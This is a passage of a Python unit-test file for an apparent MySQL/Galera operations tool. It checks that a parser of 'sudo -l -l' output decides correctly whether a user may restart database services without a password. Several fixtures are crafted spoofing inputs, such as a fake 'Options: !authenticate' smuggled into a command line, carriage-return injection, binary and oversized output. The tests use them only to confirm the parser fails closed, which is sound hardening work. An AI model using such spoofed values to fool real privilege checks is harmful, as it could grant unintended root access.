                    # Without step2, older sudo fails closed to unknown (never ok).
                    no_listing = remote_service.sudo_result(step1, 'ops', unit)
                    self.assertEqual(no_listing['status'], 'unknown')
                    res = remote_service.sudo_result(step1, 'ops', unit, listing=step2)
                    self.assertEqual(res['status'], expected)
                    want_line = expected_bin_line if out1.startswith('/bin/systemctl ') else expected_line
                    self.assertEqual(res['sudoers_line'], want_line)

        # Older sudo with Defaults listpw=never and a password rule -> denied.
        step1_path = {'exit_code': 0, 'output': '/usr/bin/systemctl restart mysql.service\n', 'outcome': 'ok'}
        listpw_never = _listing(
            'pw', 'host1', '    env_reset, listpw=never\n',
            'Sudoers entry:\n    RunAsUsers: ALL\n    RunAsGroups: ALL\n    Commands:\n\tALL\n')
        res = remote_service.sudo_result(step1_path, 'ops', unit,
                                         listing={'exit_code': 0, 'output': listpw_never, 'outcome': 'ok'})
        self.assertEqual(res['status'], 'denied')

        # Non-zero exits: denied, missing, unexpected error -> unknown (never echoed).
        for output in (
                'sudo: a password is required\n',
                'Sorry, user ops may not run sudo on db1.\n',
                "Sorry, user ops is not allowed to execute '/usr/bin/systemctl restart mysql.service'.\n",
                '',
        ):
            with self.subTest(denied_output=output):
                denied = remote_service.sudo_result(
                    {'exit_code': 1, 'output': output, 'outcome': 'error'}, 'ops', unit)
                self.assertEqual(denied['status'], 'denied')
                self.assertEqual(
                    denied['detail'],
                    'ops cannot run systemctl restart mysql.service through sudo without a password on this host.')
                self.assertEqual(denied['sudoers_line'], expected_line)

        for output in ('sh: 1: sudo: not found\n',
                       'bash: sudo: command not found\n',
                       'zsh:1: command not found: sudo\n'):
            with self.subTest(missing=output):
                missing = remote_service.sudo_result(
                    {'exit_code': 127, 'output': output, 'outcome': 'error'}, 'ops', unit)
                self.assertEqual(missing['status'], 'missing')
                self.assertEqual(missing['sudoers_line'], expected_line)

        unexpected = remote_service.sudo_result(
            {'exit_code': 1, 'output': 'sudo: /etc/sudoers is world writable\n', 'outcome': 'error'}, 'ops', unit)
        self.assertEqual(unexpected['status'], 'unknown')
        self.assertNotIn('world writable', unexpected['detail'])
        self.assertNotIn('/etc/sudoers', unexpected['detail'])

        unknown = remote_service.sudo_result(
            {'exit_code': None, 'output': '', 'outcome': 'unknown'}, 'ops', unit)
        self.assertEqual(unknown['status'], 'unknown')
        self.assertEqual(unknown['sudoers_line'], expected_line)

    def test_sudo_p12_shapes_and_hostile_outputs(self):
        unit = 'mysql.service'
        step1 = {'exit_code': 0, 'output': '/usr/bin/systemctl restart mysql.service\n', 'outcome': 'ok'}
        # P12 ambiguous shapes that must fail closed to unknown on the long-listing parser.
        p12_unknown = {
            'dir_after_nopasswd': _listing(
                'dir', 'h', _U20_DEFAULTS,
                'Sudoers entry: /etc/sudoers.d/secret_dir\n    RunAsUsers: root\n    Options: !authenticate\n'
                '    Commands:\n\t/usr/bin/systemctl restart mysql.service\n\n'
                'Sudoers entry: /etc/sudoers.d/secret_dir\n    RunAsUsers: root\n    Options: authenticate\n'
                '    Commands:\n\t/usr/bin/\n'),
            'bare': _listing(
                'bare', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/bin/systemctl\n'),
            'rx': _listing(
                'rx', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/bin/systemctl ^(restart|start|stop) mysql\\.service$\n'),
            'dg': _listing(
                'dg', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\tsha256:' + '0' * 64 + ' /usr/bin/systemctl restart mysql.service\n'),
            'nr': _listing(
                'nr', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: ALL, !root\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/bin/systemctl restart mysql.service\n'),
            'uid': _listing(
                'uid', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: #0\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/bin/systemctl restart mysql.service\n'),
            'du_defaults_nopasswd': _listing(
                'du', 'h', '    env_reset, !authenticate\n',
                'Sudoers entry:\n    RunAsUsers: root\n    Commands:\n'
                '\t/usr/bin/systemctl restart mysql.service\n'),
            'dr_defaults_authenticate': _listing(
                'dr', 'h', '    env_reset, authenticate\n',
                'Sudoers entry:\n    RunAsUsers: root\n    Commands:\n'
                '\t/usr/bin/systemctl restart mysql.service\n'),
            'other_dir_systemctl': _listing(
                'other', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/sbin/systemctl restart mysql.service\n'),
            'negation': _listing(
                'neg', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\tALL\n\t!/usr/bin/systemctl stop *\n'),
            'other_systemctl_args': _listing(
                'arg', 'h', _U20_DEFAULTS,
                'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
                '\t/usr/bin/systemctl restart mysql.service\n\t/usr/bin/systemctl reload mysql.service\n'),
        }
        for name, listing_text in p12_unknown.items():
            with self.subTest(p12=name):
                res = remote_service.sudo_result(
                    step1, 'ops', unit, listing={'exit_code': 0, 'output': listing_text, 'outcome': 'ok'})
                self.assertEqual(res['status'], 'unknown')
                self.assertNotIn('secret_dir', res['detail'])
                self.assertNotIn('/etc/sudoers', res['detail'])

        # P12 #7 (dq): quoted Defaults containing "!authenticate" must never grant ok (exact: denied).
        dq_listing = _listing(
            'dq', 'h', '    env_reset, passprompt="password, !authenticate, please: "\n',
            'Sudoers entry:\n    RunAsUsers: root\n    Commands:\n\t/usr/bin/systemctl restart mysql.service\n')
        dq_res = remote_service.sudo_result(
            step1, 'ops', unit, listing={'exit_code': 0, 'output': dq_listing, 'outcome': 'ok'})
        self.assertEqual(dq_res['status'], 'denied')

        # P12 #9 (unrel): unrelated NOPASSWD rule only -> denied on step 1 (exit 1 empty) and step 2 (no applying entry).
        unrel_step2 = _listing(
            'unrel', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n\t/usr/bin/true\n')
        self.assertEqual(remote_service.sudo_result({'exit_code': 1, 'output': '', 'outcome': 'error'}, 'ops', unit)['status'],
                         'denied')
        self.assertEqual(
            remote_service.sudo_result(step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': unrel_step2, 'outcome': 'ok'})['status'],
            'denied')

        # Irrelevant RunAsUsers (mysql only) is ignored even with a directory rule.
        irrel_runas = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n\n'
            'Sudoers entry:\n    RunAsUsers: mysql\n    Commands:\n\t/usr/bin/\n')
        self.assertEqual(
            remote_service.sudo_result(step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': irrel_runas, 'outcome': 'ok'})['status'],
            'ok')

        # Leading sudo warning lines (stderr merged) are tolerated on both step 1 and step 2.
        warn_step1 = {'exit_code': 0, 'output': 'sudo: unable to resolve host db1\n' + SUDO_1915_OPS_MYSQL, 'outcome': 'ok'}
        self.assertEqual(remote_service.sudo_result(warn_step1, 'ops', unit)['status'], 'ok')
        warn_old_step1 = {'exit_code': 0,
                          'output': 'sudo: unable to resolve host db1\n/usr/bin/systemctl restart mysql.service\n',
                          'outcome': 'ok'}
        warn_old_step2 = {'exit_code': 0,
                          'output': 'sudo: unable to resolve host db1\n' + SUDO_PROBES_OLD['1.9.5p2']['ops'][1],
                          'outcome': 'ok'}
        self.assertTrue(remote_service.sudo_needs_listing(warn_old_step1, unit))
        self.assertEqual(remote_service.sudo_result(warn_old_step1, 'ops', unit, listing=warn_old_step2)['status'], 'ok')

        # Hostile outputs: several MB, binary, fake Options in command line, CR LF, truncated.
        hostile_step1 = (
            ('several_mb', {'exit_code': 0, 'output': SUDO_1915_OPS_MYSQL + 'A' * (3 * 1024 * 1024), 'outcome': 'ok'}),
            ('binary', {'exit_code': 0, 'output': '\x00\x01\x02\ufffd' + SUDO_1915_OPS_MYSQL, 'outcome': 'ok'}),
            ('crlf', {'exit_code': 0, 'output': SUDO_1915_OPS_MYSQL.replace('\n', '\r\n'), 'outcome': 'ok'}),
            ('bare_cr_spoof', {'exit_code': 0,
                               'output': SUDO_1915_PW_MYSQL.replace('\tALL\n', '\tALL\r    Options: !authenticate\n'),
                               'outcome': 'ok'}),
            ('late_options', {'exit_code': 0,
                              'output': SUDO_1915_PW_MYSQL.replace(
                                  '    Matched:', '    Options: !authenticate\n    Matched:'),
                              'outcome': 'ok'}),
            ('truncated', {'exit_code': None, 'output': SUDO_1915_OPS_MYSQL, 'truncated': True, 'outcome': 'unknown'}),
        )
        for label, reply in hostile_step1:
            with self.subTest(hostile_step1=label):
                res = remote_service.sudo_result(reply, 'ops', unit)
                self.assertEqual(res['status'], 'unknown')

        # Fake "Options: !authenticate" inside a command line must never yield ok.
        fake_opt_1915 = (
            'Sudoers entry: /etc/sudoers.d/pw\n'
            '    RunAsUsers: root\n'
            '    Commands:\n'
            '\t/usr/bin/echo Options: !authenticate\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '    Matched: /usr/bin/systemctl restart mysql.service\n'
        )
        self.assertEqual(
            remote_service.sudo_result({'exit_code': 0, 'output': fake_opt_1915, 'outcome': 'ok'}, 'ops', unit)['status'],
            'denied')

        fake_opt_step2 = _listing(
            'pw', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Commands:\n'
            '\t/usr/bin/echo Options: !authenticate\n'
            '\t/usr/bin/systemctl restart mysql.service\n')
        self.assertEqual(
            remote_service.sudo_result(step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': fake_opt_step2, 'outcome': 'ok'})['status'],
            'unknown')

        hostile_step2 = (
            ('several_mb', {'exit_code': 0, 'output': SUDO_PROBES_OLD['1.9.5p2']['ops'][1] + 'A' * (3 * 1024 * 1024),
                            'outcome': 'ok'}),
            ('binary', {'exit_code': 0, 'output': '\x00\xff\ufffd', 'outcome': 'ok'}),
            ('crlf', {'exit_code': 0, 'output': SUDO_PROBES_OLD['1.9.5p2']['ops'][1].replace('\n', '\r\n'),
                      'outcome': 'ok'}),
            ('bare_cr_spoof', {'exit_code': 0,
                               'output': SUDO_PROBES_OLD['1.9.5p2']['pw'][1].replace(
                                   '\tALL\n', '\tALL\r    Options: !authenticate\n'),
                               'outcome': 'ok'}),
            ('late_options', {'exit_code': 0,
                              'output': SUDO_PROBES_OLD['1.9.5p2']['pw'][1].replace(
                                  '\tALL\n', '\tALL\n    Options: !authenticate\n'),
                              'outcome': 'ok'}),
            ('truncated', {'exit_code': None, 'output': SUDO_PROBES_OLD['1.9.5p2']['ops'][1],
                           'truncated': True, 'outcome': 'unknown'}),
        )
        for label, reply in hostile_step2:
            with self.subTest(hostile_step2=label):
                res = remote_service.sudo_result(step1, 'ops', unit, listing=reply)
                self.assertEqual(res['status'], 'unknown')

    def test_sudo_regate_n1_n2_and_hardening(self):
        unit = 'mysql.service'
        # N1 abuse fixtures copied verbatim from real Ubuntu 20.04 non-merged /usr (sudo 1.8.31)
        # and Debian 12 merged /usr (sudo 1.9.13p3) runs.
        nm_step1 = {'exit_code': 0, 'output': '/bin/systemctl restart mysql.service\n', 'outcome': 'ok'}
        nm_step2 = {'exit_code': 0, 'outcome': 'ok', 'output': (
            'Matching Defaults entries for nm on b62ebe7c216a:\n'
            '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin\n'
            '\n'
            'User nm may run the following commands on b62ebe7c216a:\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: ALL\n'
            '    Commands:\n'
            '\tALL\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '\t/usr/bin/systemctl start mysql.service\n'
            '\t/usr/bin/systemctl stop mysql.service\n'
        )}
        nm_res = remote_service.sudo_result(nm_step1, 'nm', unit, listing=nm_step2)
        self.assertEqual(nm_res['status'], 'unknown')
        self.assertEqual(
            nm_res['sudoers_line'],
            'nm ALL=(root) NOPASSWD: /bin/systemctl restart mysql.service, '
            '/bin/systemctl start mysql.service, /bin/systemctl stop mysql.service, '
            '/bin/systemctl start --no-block mysql.service')
        self.assertNotIn('b62ebe7c216a', nm_res['detail'])

        nmrev_step2 = {'exit_code': 0, 'outcome': 'ok', 'output': (
            'Matching Defaults entries for nmrev on b62ebe7c216a:\n'
            '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin\n'
            '\n'
            'User nmrev may run the following commands on b62ebe7c216a:\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/bin/systemctl restart mysql.service\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: ALL\n'
            '    Commands:\n'
            '\tALL\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
        )}
        nmrev_res = remote_service.sudo_result(nm_step1, 'nmrev', unit, listing=nmrev_step2)
        self.assertEqual(nmrev_res['status'], 'unknown')
        self.assertIn('/bin/systemctl restart mysql.service', nmrev_res['sudoers_line'])

        nmright_step2 = {'exit_code': 0, 'outcome': 'ok', 'output': (
            'Matching Defaults entries for nmright on b62ebe7c216a:\n'
            '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin\n'
            '\n'
            'User nmright may run the following commands on b62ebe7c216a:\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: ALL\n'
            '    Commands:\n'
            '\tALL\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/bin/systemctl restart mysql.service\n'
        )}
        nmright_res = remote_service.sudo_result(nm_step1, 'nmright', unit, listing=nmright_step2)
        self.assertEqual(nmright_res['status'], 'ok')
        self.assertEqual(
            nmright_res['sudoers_line'],
            'nmright ALL=(root) NOPASSWD: /bin/systemctl restart mysql.service, '
            '/bin/systemctl start mysql.service, /bin/systemctl stop mysql.service, '
            '/bin/systemctl start --no-block mysql.service')

        # P16b mirror on merged /usr (Debian 12, sudo 1.9.13p3): possible /bin/systemctl PASSWD
        # after definite NOPASSWD ALL must NOT give ok (truth requires a password).
        mir_step1 = {'exit_code': 0, 'output': '/usr/bin/systemctl restart mysql.service\n', 'outcome': 'ok'}
        mir_step2 = {'exit_code': 0, 'outcome': 'ok', 'output': (
            'Matching Defaults entries for mir on 9af45e2c0f52:\n'
            '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin, use_pty\n'
            '\n'
            'User mir may run the following commands on 9af45e2c0f52:\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: ALL\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\tALL\n'
            '\n'
            'Sudoers entry:\n'
            '    RunAsUsers: root\n'
            '    Options: authenticate\n'
            '    Commands:\n'
            '\t/bin/systemctl restart mysql.service\n'
        )}
        mir_res = remote_service.sudo_result(mir_step1, 'mir', unit, listing=mir_step2)
        self.assertEqual(mir_res['status'], 'unknown')
        self.assertIn('/usr/bin/systemctl restart mysql.service', mir_res['sudoers_line'])

        # No definite entry: disagreeing possible entries give unknown; agreeing ones decide.
        possible_disagree = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n')
        self.assertEqual(
            remote_service.sudo_result(nm_step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': possible_disagree, 'outcome': 'ok'})['status'],
            'unknown')
        possible_agree_ok = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n')
        self.assertEqual(
            remote_service.sudo_result(nm_step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': possible_agree_ok, 'outcome': 'ok'})['status'],
            'ok')
        possible_before_definite = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n\n'
            'Sudoers entry:\n    RunAsUsers: ALL\n    Commands:\n\tALL\n')
        self.assertEqual(
            remote_service.sudo_result(nm_step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': possible_before_definite, 'outcome': 'ok'})['status'],
            'denied')
        possible_same_tag_after = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: ALL\n    Options: !authenticate\n    Commands:\n\tALL\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n')
        self.assertEqual(
            remote_service.sudo_result(nm_step1, 'ops', unit,
                                       listing={'exit_code': 0, 'output': possible_same_tag_after, 'outcome': 'ok'})['status'],
            'ok')

        # N2 abuse fixture copied verbatim from real Ubuntu 24.04 sudo 1.9.15p5 `rd` block.
        rd_1915 = (
            'sudo: unable to resolve host 38addbc496ca: Temporary failure in name resolution\n'
            'Sudoers entry: /etc/sudoers.d/rd\n'
            '    RunAsUsers: nobody\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\tALL\n'
            '    Matched: /usr/bin/systemctl restart mysql.service\n'
        )
        rd_res = remote_service.sudo_result({'exit_code': 0, 'output': rd_1915, 'outcome': 'ok'}, 'rd', unit)
        self.assertEqual(rd_res['status'], 'unknown')
        for secret in ('nobody', '38addbc496ca', '/etc/sudoers', 'RunAsUsers'):
            self.assertNotIn(secret, rd_res['detail'])

        # N2 also rejects #0, ALL,!root and missing RunAsUsers on 1.9.15+, while accepting root, operator.
        for label, runas_line, expected in (
                ('uid_zero', '    RunAsUsers: #0\n', 'unknown'),
                ('all_not_root', '    RunAsUsers: ALL, !root\n', 'unknown'),
                ('missing_runas', '', 'unknown'),
                ('root_and_other', '    RunAsUsers: root, operator\n', 'ok'),
        ):
            with self.subTest(runas_1915=label):
                block = (
                    'Sudoers entry: /etc/sudoers.d/t\n'
                    + runas_line
                    + '    Options: !authenticate\n'
                    + '    Commands:\n\t/usr/bin/systemctl restart mysql.service\n'
                    + '    Matched: /usr/bin/systemctl restart mysql.service\n'
                )
                res = remote_service.sudo_result({'exit_code': 0, 'output': block, 'outcome': 'ok'}, 'ops', unit)
                self.assertEqual(res['status'], expected)

        # Hardening: 1.9.15p5 non-merged Matched: /bin/systemctl builds /bin/systemctl sudoers_line.
        nm_1915 = (
            'sudo: unable to resolve host fd01a291b127: Temporary failure in name resolution\n'
            'Sudoers entry: /etc/sudoers.d/nm\n'
            '    RunAsUsers: ALL\n'
            '    Commands:\n'
            '\tALL\n'
            '    Matched: /bin/systemctl restart mysql.service\n'
        )
        nm_1915_res = remote_service.sudo_result({'exit_code': 0, 'output': nm_1915, 'outcome': 'ok'}, 'nm', unit)
        self.assertEqual(nm_1915_res['status'], 'denied')
        self.assertEqual(
            nm_1915_res['sudoers_line'],
            'nm ALL=(root) NOPASSWD: /bin/systemctl restart mysql.service, '
            '/bin/systemctl start mysql.service, /bin/systemctl stop mysql.service, '
            '/bin/systemctl start --no-block mysql.service')

        # Hardening: failed step 2 after successful step 1 gives unknown, never denied (e.g. dc).
        for step2_output in (
                'sudo: a password is required\n',
                'Sorry, user ops may not run sudo on h.\n',
                'Sorry, user ops is not allowed to execute anything.\n',
                'sudo: /etc/sudoers is world writable\n',
        ):
            with self.subTest(step2_failed=step2_output):
                res = remote_service.sudo_result(
                    nm_step1, 'ops', unit,
                    listing={'exit_code': 1, 'output': step2_output, 'outcome': 'error'})
                self.assertEqual(res['status'], 'unknown')
                self.assertEqual(
                    res['sudoers_line'],
                    'ops ALL=(root) NOPASSWD: /bin/systemctl restart mysql.service, '
                    '/bin/systemctl start mysql.service, /bin/systemctl stop mysql.service, '
                    '/bin/systemctl start --no-block mysql.service')
                self.assertNotIn('/etc/sudoers', res['detail'])

    def test_sudo_restart_all_checks_exact_no_block_command(self):
        unit = 'mariadb.service'
        expected_line = (
            'ops ALL=(root) NOPASSWD: /usr/bin/systemctl restart mariadb.service, '
            '/usr/bin/systemctl start mariadb.service, /usr/bin/systemctl stop mariadb.service, '
            '/usr/bin/systemctl start --no-block mariadb.service'
        )
        expected_bin_line = expected_line.replace('/usr/bin/systemctl', '/bin/systemctl')

        self.assertEqual(
            remote_service.sudo_check_argv(unit, action='restart_all'),
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', unit],
        )
        # Bootstrap unit sudoers lists start/stop only (never restart or start --no-block).
        self.assertEqual(
            remote_service._sudoers_line('ops', galera_host.BOOTSTRAP_UNIT),
            'ops ALL=(root) NOPASSWD: /usr/bin/systemctl start mysql@bootstrap.service, '
            '/usr/bin/systemctl stop mysql@bootstrap.service',
        )
        for bad_action in ('reload', 'enable', 'status', '', None):
            with self.subTest(bad_action=bad_action), self.assertRaises(ValueError):
                remote_service.sudo_check_argv(unit, action=bad_action)
        for verb, expected_argv in (
            ('start', ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', unit]),
            ('stop', ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', unit]),
            ('galera_new_cluster', ['sudo', '-n', '-l', '-l', '--', 'galera_new_cluster']),
        ):
            with self.subTest(valid_verb=verb):
                got = remote_service.sudo_check_argv(None if verb == 'galera_new_cluster' else unit, verb=verb)
                self.assertEqual(got, expected_argv)
                self.assertEqual(galera_host._command(got, read_only=True), ' '.join(got))
        for verb in ('start', 'stop'):
            with self.subTest(bootstrap_valid=verb):
                got = remote_service.sudo_check_argv(galera_host.BOOTSTRAP_UNIT, verb=verb)
                self.assertEqual(got, ['sudo', '-n', '-l', '-l', '--', 'systemctl', verb, galera_host.BOOTSTRAP_UNIT])
                self.assertEqual(galera_host._command(got, read_only=True), ' '.join(got))
        for action in ('restart', 'restart_all'):
            with self.subTest(bootstrap_action=action), self.assertRaises(ValueError):
                remote_service.sudo_check_argv(galera_host.BOOTSTRAP_UNIT, action=action)
            with self.subTest(bootstrap_result=action), self.assertRaises(ValueError):
                remote_service.sudo_result({'exit_code': 0, 'output': '', 'outcome': 'ok'},
                                           'ops', galera_host.BOOTSTRAP_UNIT, action=action)

        # 1.9.15+ single-step: exact --no-block match succeeds; plain start match fails closed.
        ok_1915 = (
            'Sudoers entry: /etc/sudoers.d/ops\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/usr/bin/systemctl start --no-block mariadb.service\n'
            '    Matched: /usr/bin/systemctl start --no-block mariadb.service\n'
        )
        res_ok = remote_service.sudo_result({'exit_code': 0, 'output': ok_1915, 'outcome': 'ok'},
                                            'ops', unit, action='restart_all')
        self.assertEqual(res_ok['status'], 'ok')
        self.assertEqual(
            res_ok['detail'],
            'ops can run systemctl start --no-block mariadb.service through sudo without a password on this host.',
        )
        self.assertEqual(res_ok['sudoers_line'], expected_line)

        wrong_cmd_1915 = (
            'Sudoers entry: /etc/sudoers.d/ops\n'
            '    RunAsUsers: root\n'
            '    Options: !authenticate\n'
            '    Commands:\n'
            '\t/usr/bin/systemctl start mariadb.service\n'
            '    Matched: /usr/bin/systemctl start mariadb.service\n'
        )
        res_wrong = remote_service.sudo_result({'exit_code': 0, 'output': wrong_cmd_1915, 'outcome': 'ok'},
                                               'ops', unit, action='restart_all')
        self.assertEqual(res_wrong['status'], 'unknown')

        bin_pw_1915 = (
            'Sudoers entry: /etc/sudoers.d/ops\n'
            '    RunAsUsers: root\n'
            '    Commands:\n'
            '\t/bin/systemctl start --no-block mariadb.service\n'
            '    Matched: /bin/systemctl start --no-block mariadb.service\n'
        )
        res_bin_denied = remote_service.sudo_result({'exit_code': 0, 'output': bin_pw_1915, 'outcome': 'ok'},
                                                    'ops', unit, action='restart_all')
        self.assertEqual(res_bin_denied['status'], 'denied')
        self.assertEqual(res_bin_denied['sudoers_line'], expected_bin_line)
        self.assertIn('systemctl start --no-block mariadb.service', res_bin_denied['detail'])

        # Non-zero denied reply names systemctl start --no-block <unit> and suggests it in sudoers_line.
        denied_rc = remote_service.sudo_result(
            {'exit_code': 1, 'output': 'sudo: a password is required\n', 'outcome': 'error'},
            'ops', unit, action='restart_all',
        )
        self.assertEqual(denied_rc['status'], 'denied')
        self.assertEqual(
            denied_rc['detail'],
            'ops cannot run systemctl start --no-block mariadb.service through sudo without a password on this host.',
        )
        self.assertEqual(denied_rc['sudoers_line'], expected_line)

        # Older sudo two-step: full suggested sudoers works for BOTH restart and restart_all;
        # missing --no-block gives ok for restart and denied for restart_all; stale "--" gives unknown.
        step1_nb = {'exit_code': 0, 'output': '/usr/bin/systemctl start --no-block mariadb.service\n', 'outcome': 'ok'}
        step1_plain_start = {'exit_code': 0, 'output': '/usr/bin/systemctl start mariadb.service\n', 'outcome': 'ok'}
        step1_restart = {'exit_code': 0, 'output': '/usr/bin/systemctl restart mariadb.service\n', 'outcome': 'ok'}
        self.assertTrue(remote_service.sudo_needs_listing(step1_nb, unit, action='restart_all'))
        self.assertFalse(remote_service.sudo_needs_listing(step1_plain_start, unit, action='restart_all'))
        self.assertFalse(remote_service.sudo_needs_listing(step1_nb, unit, action='restart'))

        full_listing = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mariadb.service\n'
            '\t/usr/bin/systemctl start mariadb.service\n'
            '\t/usr/bin/systemctl stop mariadb.service\n'
            '\t/usr/bin/systemctl start --no-block mariadb.service\n',
        )
        self.assertEqual(
            remote_service.sudo_result(step1_restart, 'ops', unit,
                                       listing={'exit_code': 0, 'output': full_listing, 'outcome': 'ok'},
                                       action='restart')['status'],
            'ok',
        )
        self.assertEqual(
            remote_service.sudo_result(step1_nb, 'ops', unit,
                                       listing={'exit_code': 0, 'output': full_listing, 'outcome': 'ok'},
                                       action='restart_all')['status'],
            'ok',
        )

        without_nb_listing = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mariadb.service\n'
            '\t/usr/bin/systemctl start mariadb.service\n'
            '\t/usr/bin/systemctl stop mariadb.service\n',
        )
        self.assertEqual(
            remote_service.sudo_result(step1_restart, 'ops', unit,
                                       listing={'exit_code': 0, 'output': without_nb_listing, 'outcome': 'ok'},
                                       action='restart')['status'],
            'ok',
        )
        self.assertEqual(
            remote_service.sudo_result(step1_nb, 'ops', unit,
                                       listing={'exit_code': 0, 'output': without_nb_listing, 'outcome': 'ok'},
                                       action='restart_all')['status'],
            'denied',
        )

        stale_dash_listing = _listing(
            'ops', 'h', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl start --no-block -- mariadb.service\n',
        )
        self.assertEqual(
            remote_service.sudo_result(step1_nb, 'ops', unit,
                                       listing={'exit_code': 0, 'output': stale_dash_listing, 'outcome': 'ok'},
                                       action='restart_all')['status'],
            'unknown',
        )

        # check_sudo runs exact argv through read_only allowlist and handles two-step older sudo.
        seen = []
        replies = [step1_nb, {'exit_code': 0, 'output': full_listing, 'outcome': 'ok'}]

        def fake_run(argv, allow_truncated=False):
            self.assertTrue(allow_truncated)
            galera_host._command(argv, read_only=True)
            seen.append(list(argv))
            return replies.pop(0)

        checked = remote_service.check_sudo(fake_run, 'ops', unit, action='restart_all')
        self.assertEqual(checked['status'], 'ok')
        self.assertEqual(seen, [
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', unit],
            ['sudo', '-n', '-l', '-l'],
        ])
        all_seen = []
        all_checked = remote_service.check_sudo(lambda argv, **kw: all_seen.append(argv), 'ALL', unit, action='restart_all')
        self.assertEqual(all_checked['status'], 'unknown')
        self.assertIsNone(all_checked['sudoers_line'])
        self.assertEqual(all_seen, [])


class RemoteServiceReadAndSchemaTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix='myflames-remote-svc-')
        self.addCleanup(self.temp.cleanup)
        env = mock.patch.dict(os.environ, HOME=self.temp.name, USERPROFILE=self.temp.name,
                              MYFLAMES_SECRET_BACKEND='vault')
        env.start()
        self.addCleanup(env.stop)
        self.store = WorkspaceStore(Path(self.temp.name) / 'private' / 'workspace.sqlite3')
        self.profile = self.store.save('profile', {'name': 'db1', 'host': 'db1.example', 'port': 3306, 'user': 'reader'}, 'p1')
        self.ssh = ssh_connections.save(self.store, {'connection': {
            'name': 'DB SSH', 'host': 'db1.example', 'user': 'operator', 'auth': 'agent'}})['connection']

